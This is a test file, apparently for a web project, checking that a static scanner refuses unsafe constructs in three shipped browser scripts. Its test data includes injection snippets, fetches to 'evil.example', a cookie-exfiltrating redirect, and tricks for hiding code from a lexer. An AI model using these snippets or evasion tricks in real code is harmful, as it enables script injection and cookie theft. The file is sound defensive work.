// A port of the tests in cb-v0.6.3:crates/cb/src/pages/script_check.rs: the scan over the shipped
// scripts and its negative cases. `include_str!` of the scripts is a read of web/assets/*.js.
import { test } from "node:test";
import assert from "node:assert/strict";
import { readdirSync, readFileSync } from "node:fs";
import {
  COPY_FALLBACK, ENHANCE_JS, LIB_JS, MENU_CLOSE, RESEARCH_JS, SCRIPTS, THEME_SYSTEM, WIN_MOVE,
  R_BACKSLASH, R_BRACKET, R_CHAR, R_CONST, R_DECLARE, R_ESCAPE, R_FETCH, R_GLOBAL, R_GUARD, R_HASH,
  R_HTML_COMMENT, R_LINE, R_LITERAL, R_MEMBER, R_OPEN, R_PIN, R_PINNED_LINE, R_SELECTOR, R_SLASH,
  R_TABLE, R_TEMPLATE, R_TIMER, R_UNTERMINATED, R_WORD,
  lex, scan, tableNames, type Expect,
} from "./script-check/scan.ts";

const assets = new URL("../assets/", import.meta.url);
const read = (n: string) => readFileSync(new URL(n, assets), "utf8");
const RESEARCH = read("research.js");
const ENHANCE = read("enhance.js");
const LIB = read("lib.js");
const SRC: Record<string, string> = { "research.js": RESEARCH, "enhance.js": ENHANCE, "lib.js": LIB };

/** Rust's `str::replacen(from, to, 1)`. */
const replacen = (s: string, from: string, to: string): string => {
  const i = s.indexOf(from);
  return i < 0 ? s : s.slice(0, i) + to + s.slice(i + from.length);
};
/** Rust's `str::replace`. */
const replaceAll = (s: string, from: string, to: string): string => s.split(from).join(to);
const count = (s: string, pat: string): number => s.split(pat).length - 1;

/** `src` with `snippet` appended must be refused by `rule` (among whatever else). */
function refused(x: Expect, src: string, snippet: string, rule: string): void {
  const probs = scan(`${src}\n${snippet}\n`, x);
  assert.ok(probs.some((p) => p.includes(`[${rule}]`)), `${x.name}: ${JSON.stringify(snippet)} not refused by [${rule}]: ${JSON.stringify(probs)}`);
}

test("every shipped script uses only safe constructs", () => {
  for (const x of SCRIPTS) assert.deepEqual(scan(SRC[x.name]!, x), [], x.name);
});

// Rust also scans a built site's assets/ (crate::pages::layout::fixture_site): there is no cb here to
// build one, so this is the source half only.
test("the shipped scripts are exactly lib.js, enhance.js, research.js", () => {
  const js = readdirSync(assets).filter((n) => n.endsWith(".js")).sort();
  assert.deepEqual(js, SCRIPTS.map((x) => x.name).sort());
  assert.deepEqual(js, ["enhance.js", "lib.js", "research.js"]);
});

test("messages name the line and the rule", () => {
  const p = scan(`${LIB}\n\nx.innerHTML = s;\n`, LIB_JS);
  const lines = LIB.endsWith("\n") ? LIB.split("\n").length - 1 : LIB.split("\n").length;
  const want = `lib.js:${lines + 3}: [${R_WORD}] "innerHTML" is refused as an identifier anywhere`;
  assert.ok(p.some((m) => m.startsWith(want)), JSON.stringify(p));
  // A common word says what it is: refused as an identifier anywhere.
  const p2 = scan(`${RESEARCH}\nvar t = x.domain;\n`, RESEARCH_JS);
  assert.ok(p2.some((m) => m.includes('"domain" is refused as an identifier anywhere')), JSON.stringify(p2));
  // A problem with the whole file names no line.
  const p3 = scan(replaceAll(ENHANCE, "value = safeUrl(value);", "value = value;"), ENHANCE_JS);
  assert.ok(p3.some((m) => m.startsWith(`enhance.js: [${R_GUARD}]`)), JSON.stringify(p3));
});

// Each snippet is refused, in research.js and in enhance.js, by the rule named.
test("the scan finds each forbidden construct", () => {
  const cases: [string, string][] = [
    // markup and code from strings
    ["x.innerHTML = s;", R_WORD],
    ["x.outerHTML = s;", R_WORD],
    ["x.insertAdjacentHTML('beforeend', s);", R_WORD],
    ["e.setHTMLUnsafe(s);", R_WORD],
    ["Document.parseHTMLUnsafe(s);", R_WORD],
    ["Document.parseHTMLUnsafe(s);", R_GLOBAL],
    ["document.write(s);", R_MEMBER],
    ["x.write(s);", R_MEMBER],
    ["eval(s);", R_WORD],
    ["new Function(s)();", R_WORD],
    ["var t = `${s}`;", R_TEMPLATE],
    // escaped identifiers and line terminators the lexer does not treat as such
    ["\\u0065val(s);", R_BACKSLASH],
    ["e.inner\\u0048TML = s;", R_BACKSLASH],
    // a `/` off the pinned lines, whatever it would be
    ["var q = 1 / '2';", R_SLASH],
    ["var q = a / b;", R_SLASH],
    ["q /= 2;", R_SLASH],
    ["var r = /^[a-z][a-z0-9 -]*$/;", R_SLASH],
    // timers
    ['setTimeout("go()", 1);', R_TIMER],
    ["setTimeout(s, 1);", R_TIMER],
    ["setTimeout(`go()`, 1);", R_TIMER],
    ["setInterval(function () {}, 1);", R_WORD],
    // URLs and handlers outside attr()
    ["a.href = s;", R_MEMBER],
    ["a.href=s;", R_MEMBER],
    ["a.src=x;", R_MEMBER],
    ["a.hostname = s;", R_MEMBER],
    ["a.host = s;", R_MEMBER],
    ["a.protocol = s;", R_MEMBER],
    ["a.ping = s;", R_MEMBER],
    ['a.getAttributeNode("href").value = s;', R_WORD],
    ["e.attributes[0].value = s;", R_MEMBER],
    ["new Audio(s);", R_WORD],
    ['a [ "href" ] = s;', R_BRACKET],
    ['a["href"] = s;', R_BRACKET],
    ['a["onclick"] = f;', R_BRACKET],
    ['a["inner" + "HTML"] = s;', R_BRACKET],
    ["a.onclick = f;", R_MEMBER],
    ["a.onmouseover=f;", R_MEMBER],
    ["a.style.color = s;", R_PIN],
    ["a.style = s;", R_PIN],
    ["a.classList.add(s);", R_WORD],
    ["e.className = s;", R_PIN],
    ['a.setAttribute("onclick", s);', R_PIN],
    ["a.setAttribute(k, s);", R_PIN],
    ["a.setAttributeNS(null, k, s);", R_WORD],
    ['x.removeAttributeNS(null, "onclick");', R_WORD],
    ['x.toggleAttribute("hidden");', R_WORD],
    // elements outside el()/svg()
    ['document.createElement("script").textContent = data;', R_PIN],
    ['document.createElement("iframe");', R_PIN],
    ["var t = document.createElementNS(SVG, s);", R_PIN],
    // the tables
    ['ATTRS["onclick"] = 1;', R_PIN],
    ["ATTRS.onclick = 1;", R_PIN],
    ["var o = ATTRS;", R_PIN],
    ["TAGS.script = 1;", R_PIN],
    // computed members and string keys
    ["x[k] = s;", R_BRACKET],
    ["a.b[k] = s;", R_BRACKET],
    ["x[k](s);", R_BRACKET],
    ["document[k](s);", R_BRACKET],
    ["window[k] = s;", R_BRACKET],
    ['Reflect.set(e, "innerHTML", s);', R_WORD],
    ['Object.getOwnPropertyDescriptor(Object.getPrototypeOf(function(){}), "constructor").value(s)();', R_WORD],
    ["Object.getPrototypeOf(x);", R_GLOBAL],
    // the window by its other names, declared or not
    ["parent.x = s;", R_GLOBAL],
    ["x = parent;", R_GLOBAL],
    ["parent.name = s;", R_GLOBAL],
    ['parent.navigation.navigate("https:" + "//evil.example/");', R_GLOBAL],
    ["parent.navigation.navigate(u);", R_WORD],
    ["var n = new parent.Image(); n.srcset = u;", R_GLOBAL],
    ["parent.navigator.clipboard.readText();", R_GLOBAL],
    ["function g(top) { return top; } top.navigation.navigate(u);", R_DECLARE],
    ["function g(top) { return top; } top.x = u;", R_GLOBAL],
    ['x.addEventListener("click", function (ev) { ev.view.x = u; });', R_MEMBER],
    ["ev.composedPath()[2].x = u;", R_MEMBER],
    ["ev.srcElement.x = u;", R_MEMBER],
    ["ev.source.x = u;", R_MEMBER],
    ["var name = s;", R_DECLARE],
    ["function f(status) { return status; }", R_DECLARE],
    ["function close() {}", R_DECLARE],
    ["name = s;", R_GLOBAL],
    ["new Image();", R_GLOBAL],
    ["new Option(s);", R_GLOBAL],
    ["clientInformation.x = s;", R_GLOBAL],
    ["onerror = f;", R_GLOBAL],
    ["frames.x = s;", R_GLOBAL],
    ["new Element();", R_GLOBAL],
    ["Node.prototype.x = s;", R_GLOBAL],
    ["HTMLElement.prototype.x = s;", R_GLOBAL],
    ["this.x = s;", R_GLOBAL],
    ["top.x = s;", R_GLOBAL],
    ["opener.x = s;", R_GLOBAL],
    ["document.title = s;", R_GLOBAL],
    ["e.ownerDocument.title = s;", R_MEMBER],
    ["e.getRootNode().title = s;", R_MEMBER],
    ["Object.assign(a, {onclick: f});", R_WORD],
    ["L.assign(u);", R_WORD],
    ["var document = x;", R_DECLARE],
    ["function f(window) { return window; }", R_DECLARE],
    ["function f(a, Object) { return Object; }", R_DECLARE],
    // navigation and other origins
    ["location = s;", R_PIN],
    ["location.assign(s);", R_PIN],
    ["location.replace(s);", R_PIN],
    ["location.href = s;", R_PIN],
    ["window.location.href = s;", R_PIN],
    ["x.location = s;", R_PIN],
    ['history.pushState(null, "", s);', R_WORD],
    ['history.replaceState(null, "", s);', R_PIN],
    ["history.back();", R_PIN],
    ['sessionStorage.setItem("cb-theme", t);', R_PIN],
    ['document.execCommand("insertHTML", false, s);', R_PIN],
    ["navigator.sendBeacon(u, s);", R_WORD],
    ["navigator.serviceWorker.register(s);", R_GLOBAL],
    ["window.open(s);", R_GLOBAL],
    ["x.open(s);", R_OPEN],
    ["document.cookie = s;", R_WORD],
    ["document.domain = s;", R_WORD],
    ['parent.postMessage(s, "*");', R_WORD],
    ['import("./x.js");', R_WORD],
    ['fetch("https://evil.example/" + s);', R_FETCH],
    ["fetch(s);", R_FETCH],
    ['fetch(ROOT + "//evil");', R_FETCH],
    ["fetch(ROOT + path);", R_FETCH],
    ["document.querySelectorAll(s);", R_SELECTOR],
    ['x.querySelector("a" + s);', R_SELECTOR],
    ['var u = "http://x/";', R_LITERAL],
    ['var u = "https://evil.example/";', R_LITERAL],
    ["var u = 'javascript:alert(1)';", R_LITERAL],
    // an escape would let a literal spell what the literal checks look for
    ['var u = "java\\u0073cript:alert(1)";', R_ESCAPE],
    ['var u = "https:\\/\\/evil.example/";', R_ESCAPE],
    ["var u = 'j\\x61vascript:x';", R_ESCAPE],
    ['var u = "a\\tb";', R_ESCAPE],
    ["ROOT = s;", R_CONST],
    ["ROOT += s;", R_CONST],
    ["globalThis.x = s;", R_WORD],
    ["self.x = s;", R_WORD],
    ["({}).constructor.constructor(s)();", R_WORD],
    ["o.__proto__ = s;", R_WORD],
    ['Object.defineProperty(a, "onclick", s);', R_WORD],
    ["new XMLHttpRequest();", R_WORD],
    ["new WebSocket(s);", R_WORD],
  ];
  for (const x of [RESEARCH_JS, ENHANCE_JS]) {
    for (const [snippet, rule] of cases) refused(x, SRC[x.name]!, snippet, rule);
  }
});

// Each allowance enhance.js has is exactly as wide as its pinned text: the neighbours are refused,
// and by the rule named; research.js has none of them.
test("enhance.js allowances admit only their own shape", () => {
  const src = ENHANCE;
  const enhance: [string, string][] = [
    // location: reading the hash, and the one checked redirect
    ["location.hash = s;", R_GLOBAL],
    ["location.hash += s;", R_GLOBAL],
    ["location = s;", R_PIN],
    ["location.replace(s);", R_PIN],
    ["location.replace(legacy);", R_PIN],
    ["location.href = s;", R_PIN],
    ["location.assign(s);", R_PIN],
    ["location.hash.x = s;", R_GLOBAL],
    ["var legacy = s; if (legacy !== null) location.replace(legacy);", R_PIN],
    // history: none at all
    ['history.replaceState(null, "", s);', R_PIN],
    ['history.replaceState(null, "", "/evil");', R_PIN],
    ['history.pushState(null, "", s);', R_WORD],
    // removeAttribute: the theme's data-theme and a menu's open, once each
    ['x.removeAttribute("onclick");', R_PIN],
    ['x.removeAttribute("hidden");', R_PIN],
    ["x.removeAttribute(k);", R_PIN],
    ['x.removeAttribute("open");', R_PIN],
    ['html.removeAttribute("data-theme");', R_PIN],
    // the join page's picker: no class but through el() and attr()
    ['c.className = "joincard hidden";', R_PIN],
    ['c.classList.add("hidden");', R_WORD],
    // localStorage: one key, read and written as pinned
    ["localStorage.setItem(k, v);", R_PIN],
    ["localStorage.getItem(k);", R_PIN],
    ["localStorage.clear();", R_PIN],
    ['localStorage["cb-theme"] = s;', R_PIN],
    ['sessionStorage.getItem("cb-theme");', R_PIN],
    // the copy fallback
    ['document.execCommand("copy");', R_PIN],
    ['x.execCommand("copy");', R_PIN],
    ['document.execCommand("insertHTML", false, s);', R_PIN],
    // the clipboard: write only
    ["navigator.clipboard.readText();", R_GLOBAL],
    ["navigator.clipboard = s;", R_GLOBAL],
    ["navigator.userAgent;", R_GLOBAL],
    // CB is lib.js's, frozen, and never written here
    ["CB = {};", R_GLOBAL],
    ["CB.legacyTarget = function () { return s; };", R_GLOBAL],
    ["CB.other(s);", R_GLOBAL],
    // the one request
    ['fetch("../state.json");', R_FETCH],
    ["fetch(ROOT + s);", R_FETCH],
    ['fetch("https://api.github.com/repos");', R_FETCH],
    ["document.querySelector(sel);", R_SELECTOR],
  ];
  for (const [snippet, rule] of enhance) refused(ENHANCE_JS, src, snippet, rule);
  const research: [string, string][] = [
    ["location.hash;", R_PIN],
    ['localStorage.getItem("cb-theme");', R_PIN],
    ['document.execCommand("copy");', R_PIN],
    ["navigator.clipboard.writeText(s);", R_GLOBAL],
    ['history.replaceState(null, "", s);', R_PIN],
    ["CB.relTime(s);", R_GLOBAL],
    ['x.removeAttribute("onclick");', R_PIN],
    ['x.removeAttribute("open");', R_PIN],
    ['n.removeAttribute("aria-current");', R_PIN],
  ];
  for (const [snippet, rule] of research) refused(RESEARCH_JS, RESEARCH, snippet, rule);
});

// The one inline style is WIN_MOVE, once, in enhance.js: a second copy, another property, another
// value or element, `style` or `setProperty` used any other way, or the same line in another script
// is refused.
test("WIN_MOVE pin admits only its line", () => {
  const src = ENHANCE;
  assert.equal(count(src, WIN_MOVE), 1);
  for (const snippet of [
    WIN_MOVE,
    'w.style.setProperty("--wz", (wx = CB.winClamp(x, lx, hx)) + "px");',
    'w.style.setProperty("color", s);',
    'w.style.setProperty("--wx", s);',
    'w.style.setProperty("--wx", (wx = CB.winClamp(x, lx, hx)) + "px");',
    'e.style.setProperty("--wx", (wx = CB.winClamp(x, lx, hx)) + "px"); e.style.setProperty("--wy", (wy = CB.winClamp(y, ly, hy)) + "px");',
    'w.style.removeProperty("--wx");',
    "w.style.color = s;",
    "w.style = s;",
    "var st = w.style;",
    'r.setProperty("--wx", "1px");',
    'setProperty("--wx", "1px");',
  ]) {
    refused(ENHANCE_JS, src, snippet, R_PIN);
  }
  refused(ENHANCE_JS, src, "w.style.cssText = s;", R_WORD);
  refused(ENHANCE_JS, src, 'w.attributeStyleMap.set("color", s);', R_WORD);
  refused(RESEARCH_JS, RESEARCH, WIN_MOVE, R_PIN);
  refused(LIB_JS, LIB, WIN_MOVE, R_PIN);
  // A pinned text matches only where it starts: not inside a longer name or as a member of another
  // object (the shipped copy replaced, so the count alone would pass).
  for (const [pin, moved] of [
    [WIN_MOVE, `n${WIN_MOVE}`],
    [WIN_MOVE, `o.${WIN_MOVE}`],
    [MENU_CLOSE, `o.${MENU_CLOSE}`],
    [THEME_SYSTEM, `x${THEME_SYSTEM}`],
  ] as const) {
    const p = scan(replacen(src, pin, moved), ENHANCE_JS);
    assert.ok(p.some((m) => m.includes(`[${R_PIN}]`)), `${moved}: ${JSON.stringify(p)}`);
  }
  refused(ENHANCE_JS, src, "o.location.hash;", R_PIN);
  void COPY_FALLBACK;
});

// lib.js is pure: no DOM, no requests, no storage, no navigation.
test("lib.js stays pure", () => {
  for (const [snippet, rule] of [
    ['document.getElementById("x");', R_GLOBAL],
    ["e.setAttribute(key, value);", R_PIN],
    ["e.className = cls;", R_PIN],
    ["var ATTRS = Object.freeze({ id: 1 });", R_PIN],
    ["window.x = s;", R_GLOBAL],
    ["window.CB.x = s;", R_GLOBAL],
    ['fetch(ROOT + "state.json", { cache: "no-store" });', R_FETCH],
    ["location.hash;", R_PIN],
    ['localStorage.getItem("cb-theme");', R_PIN],
    ["CB = null;", R_CONST],
    ["module.id = s;", R_GLOBAL],
    ["navigator.clipboard.writeText(s);", R_GLOBAL],
  ] as const) {
    refused(LIB_JS, LIB, snippet, rule);
  }
});

test("a missing guard or a widened table is refused", () => {
  for (const x of [RESEARCH_JS, ENHANCE_JS]) {
    const clean = SRC[x.name]!;
    for (const [from, to, rule] of [
      ["var ATTRS = Object.freeze({", "var ATTRS = ({", R_GUARD],
      ["var ATTRS = Object.freeze({", "var ATTRS = Object.freeze({\n    onclick: 1,", R_TABLE],
      ["var TAGS = Object.freeze({", "var TAGS = Object.freeze({\n    script: 1,", R_TABLE],
      ["if (!has(ATTRS, key)) throw", "if (false) throw", R_GUARD],
      ["value = safeUrl(value);", "value = value;", R_GUARD],
      ["if (!has(TAGS, tag)) throw", "if (false) throw", R_GUARD],
      ["if (!/^[a-z][a-z0-9 -]*$/.test(cls)) throw", "if (false) throw", R_GUARD],
    ] as const) {
      const src = replaceAll(clean, from, to);
      assert.notEqual(src, clean, from);
      const p = scan(src, x);
      assert.ok(p.some((m) => m.includes(`[${rule}]`)), `${x.name}: ${to}: ${JSON.stringify(p)}`);
    }
  }
  // enhance.js's tables are exactly these: `button` came with the hub's window controls.
  const tables = (table: string) => tableNames(ENHANCE, table)!;
  assert.deepEqual(tables("TAGS"), ["a", "bdi", "button", "label", "li", "option", "p", "select", "span", "ul"]);
  assert.deepEqual(tables("ATTRS"), ["class", "href", "rel", "title", "id", "for", "value", "aria-label", "aria-live", "data-theme"]);
  // enhance.js: the redirect only right after its check.
  let src = replacen(ENHANCE, "if (legacy !== null) location.replace(legacy);", "location.replace(legacy);");
  assert.notEqual(src, ENHANCE);
  assert.ok(scan(src, ENHANCE_JS).some((m) => m.includes(`[${R_PIN}]`)));
  src = replacen(LIB, "var CB = Object.freeze({", "var CB = ({");
  assert.ok(scan(src, LIB_JS).some((m) => m.includes(`[${R_GUARD}]`)));
  // A pinned line removed, changed or repeated is refused by its count.
  for (const [from, to] of [
    ["    var s = (nowMs - t) / 1000;\n", "    var s = nowMs - t;\n"],
    ["    var s = (nowMs - t) / 1000;\n", "    var s = (nowMs - t) / 1000;\n    var s = (nowMs - t) / 1000;\n"],
  ] as const) {
    const s2 = replacen(LIB, from, to);
    assert.notEqual(s2, LIB);
    const p = scan(s2, LIB_JS);
    assert.ok(p.some((m) => m.startsWith(`lib.js: [${R_PINNED_LINE}]`)), JSON.stringify(p));
  }
});

// The nine ways found to hide code from an earlier lexer, and the neighbours of each. Each is
// inserted as new lines into the real script, so every pinned line and text keeps its count: the
// refusal comes from the rule named, never from a count.
test("code cannot hide from the lexer", () => {
  const ANCHOR = "  function has(o, k) { return Object.prototype.hasOwnProperty.call(o, k); }\n";
  const shapes: [string, string][] = [
    // the first review: a regex JavaScript reads where this lexer saw a division
    ['if (s) /"/.test(s); e.innerHTML = s; //"', R_SLASH],
    ['if (s) {} else /"/.test(s); e.innerHTML = s; //"', R_SLASH],
    ['throw /"/; e.innerHTML = s; //"', R_SLASH],
    ["var y = {} / 1; e.write(s); var z = 1 / 2;", R_SLASH],
    ["i++ / 1; e.write(s); var t = 1 /2;", R_SLASH],
    // ... and a line JavaScript ends where this lexer would not
    ["// x\u2028e.innerHTML = s;", R_LINE],
    ["// x\u2029e.innerHTML = s;", R_LINE],
    ["// x\re.innerHTML = s;", R_LINE],
    // the second review: a `/` in a regex's character class
    ["if (s) /[//]/.test(s); e.innerHTML = s;", R_SLASH],
    ["if (s) {} else /[//]/.test(s); e.innerHTML = s;", R_SLASH],
    ["while (s) /[//]/.test(s); e.innerHTML = s;", R_SLASH],
    ["if (s) /[/*]/.test(s); e.innerHTML = s; // */", R_SLASH],
    // a keyword used as a property or variable name before a slash
    ['var u = t.of /-/g; var a = "/; e.innerHTML = s; //";', R_SLASH],
    ['var u = t.return /-/g; var a = "/; e.innerHTML = s; //";', R_SLASH],
    // HTML-like comments (Annex B)
    ["x = 1; <!-- /*\ne.innerHTML = s;\n// */", R_HTML_COMMENT],
    ["--> /*\ne.innerHTML = s;\n// */", R_HTML_COMMENT],
    // non-ASCII white space around a computed call
    ["var f = e[k]\u00A0(s);", R_CHAR],
    ["var f = e[k]\u2003(s);", R_CHAR],
    ["var f = e[k]\uFEFF(s);", R_CHAR],
    ["var f = e[k]\u000b(s);", R_CHAR],
    // a string that continues onto the next line
    ['var a = "x\\\ne.innerHTML = s; //";', R_UNTERMINATED],
    ['var a = "x\u2028e.innerHTML = s; //";', R_LINE],
    // a pinned line's text with more on its line is not that pinned line
    ['var ROOT = /^(\\.\\.\\/)*$/.test(root) ? root : ""; /[/]/; e.innerHTML = s;', R_SLASH],
  ];
  for (const x of [RESEARCH_JS, ENHANCE_JS]) {
    const clean = SRC[x.name]!;
    assert.equal(count(clean, ANCHOR), 1, x.name);
    for (const [shape, rule] of shapes) {
      const src = replacen(clean, ANCHOR, `${ANCHOR}${shape}\n`);
      const p = scan(src, x);
      assert.ok(p.some((m) => m.includes(`[${rule}]`)), `${x.name}: ${JSON.stringify(shape)} not refused by [${rule}]: ${JSON.stringify(p)}`);
      assert.ok(!p.some((m) => m.startsWith(`${x.name}: [`)), `${x.name}: ${JSON.stringify(shape)} changed a count: ${JSON.stringify(p)}`);
    }
  }
});

// The reviewer's three hashbang probes, prepended to each real script: at byte 0 (a hashbang, which
// JavaScript reads as a comment, hiding the `/*` the scan would see), after a BOM (decoders drop it,
// so still a hashbang), and after spaces or blank lines (no hashbang: a syntax error). Each is
// refused by `#`, and no count changes.
test("a hashbang or private name is refused", () => {
  const probes = [
    '#! /*\nvar q = document.getElementById("x"); q.innerHTML = location.hash; eval(location.hash);\n// */\n',
    '#!/*\nwindow.location.assign("https://evil.example/" + document.cookie);\n*/\n',
    '#! /*\nglobalThis.PWNED = eval("1+1");\n// */\n',
  ];
  for (const x of SCRIPTS) {
    const clean = SRC[x.name]!;
    for (const probe of probes) {
      for (const lead of ["", "\uFEFF", "  ", "\n\n", "\t"]) {
        const p = scan(`${lead}${probe}${clean}`, x);
        assert.ok(p.some((m) => m.includes(`[${R_HASH}]`)), `${x.name}: ${JSON.stringify(lead + probe)}: ${JSON.stringify(p)}`);
        if (lead === "\uFEFF") assert.ok(p.some((m) => m.includes(`[${R_CHAR}]`)));
        assert.ok(!p.some((m) => m.startsWith(`${x.name}: [`)), JSON.stringify(p));
      }
    }
    // A private name, in a class the scripts never declare.
    const p = scan(`${clean}\nclass A { #x = 1; }\n`, x);
    assert.ok(p.some((m) => m.includes(`[${R_HASH}]`)), JSON.stringify(p));
  }
});

// A pinned line is matched after trimming spaces and tabs only: a NEL (which JavaScript refuses in
// code) before one is not trimmed away, and is refused.
test("a NEL before a pinned line is refused", () => {
  let src = replacen(LIB, "  var SLUG = ", "  \u0085var SLUG = ");
  assert.notEqual(src, LIB);
  const p = scan(src, LIB_JS);
  assert.ok(p.some((m) => m.includes(`[${R_CHAR}]`)), JSON.stringify(p));
  assert.ok(p.some((m) => m.startsWith(`lib.js: [${R_PINNED_LINE}]`)));
  // A tab is trimmed like a space.
  src = replacen(LIB, "  var SLUG = ", "\tvar SLUG = ");
  assert.deepEqual(scan(src, LIB_JS), []);
});

// A pinned line must leave the lexer in code: one that opens a comment, a string or a regular
// expression it does not close is refused, and the next line is lexed as code.
test("a pinned line must end in code", () => {
  for (const [line, src] of [
    ["var a = /x/; /* x", "var a = /x/; /* x\ne.innerHTML = s; // */\n"],
    ['var a = 1 / 2; "x', 'var a = 1 / 2; "x\ne.innerHTML = s;\n'],
    ["var a = (/x", "var a = (/x\ne.innerHTML = s;\n"],
  ] as const) {
    const lx = lex(src, [[line, 1]]);
    assert.deepEqual(lx.lineCounts, [1]);
    assert.ok(lx.problems.some(([, r]) => r === R_PINNED_LINE), `${line}: ${JSON.stringify(lx.problems)}`);
    const code = Buffer.from(lx.blank).toString("utf8");
    assert.ok(code.includes("e.innerHTML = s;"), `${line}: ${JSON.stringify(code)}`);
  }
  // Inside a block comment a pinned line's text is comment, not that pinned line.
  const lx = lex("/*\nvar a = 1 / 2;\n*/\n", [["var a = 1 / 2;", 1]]);
  assert.deepEqual(lx.lineCounts, [0]);
});

// Each pinned line appears in its script exactly as many times as its row says, counted without the
// lexer.
test("every pinned line appears its count", () => {
  for (const x of SCRIPTS) {
    const lines = SRC[x.name]!.split("\n").map((l) => l.replace(/^[ \t]+/, ""));
    for (const [text, n] of x.lines) assert.equal(lines.filter((l) => l === text).length, n, `${x.name}: ${text}`);
  }
});

// No pinned line starts with `/`: such a line would be a comment, or a regular expression whose
// meaning depends on the line before it, which the pin does not cover.
test("no pinned line starts with a slash", () => {
  for (const x of SCRIPTS) for (const [text] of x.lines) assert.ok(!text.startsWith("/"), `${x.name}: ${text}`);
});

// A word in a comment or in a string is not code, a comparison is not an assignment, and a `/`,
// `<!--` or `-->` or non-ASCII text in a string, or a `/` in a comment, is allowed.
test("comments, strings and comparisons pass", () => {
  const ok =
    `${RESEARCH}\n// innerHTML, location, eval( and a.href = s are never used; a / b\n` +
    `/* document.write(s) */\nvar note = "no innerHTML, location or eval here";\n` +
    `function retrieval(x) { return x.count == 1 && R[x] === 2 && slots[x] = 3; }\n` +
    `var path = "a/b <!-- c --> − #!" + 'd/e'; // #! x\n/* a\n b / c\n*/\n` +
    `var n = 0x1F + 1_000 + 1e-9 + .5 + 2 ** 3, big = 1n, o = n?.toFixed;\n`;
  assert.deepEqual(scan(ok, RESEARCH_JS), []);
});

// The Rust test of the same name also needs the Rust sources; nothing here reads them.
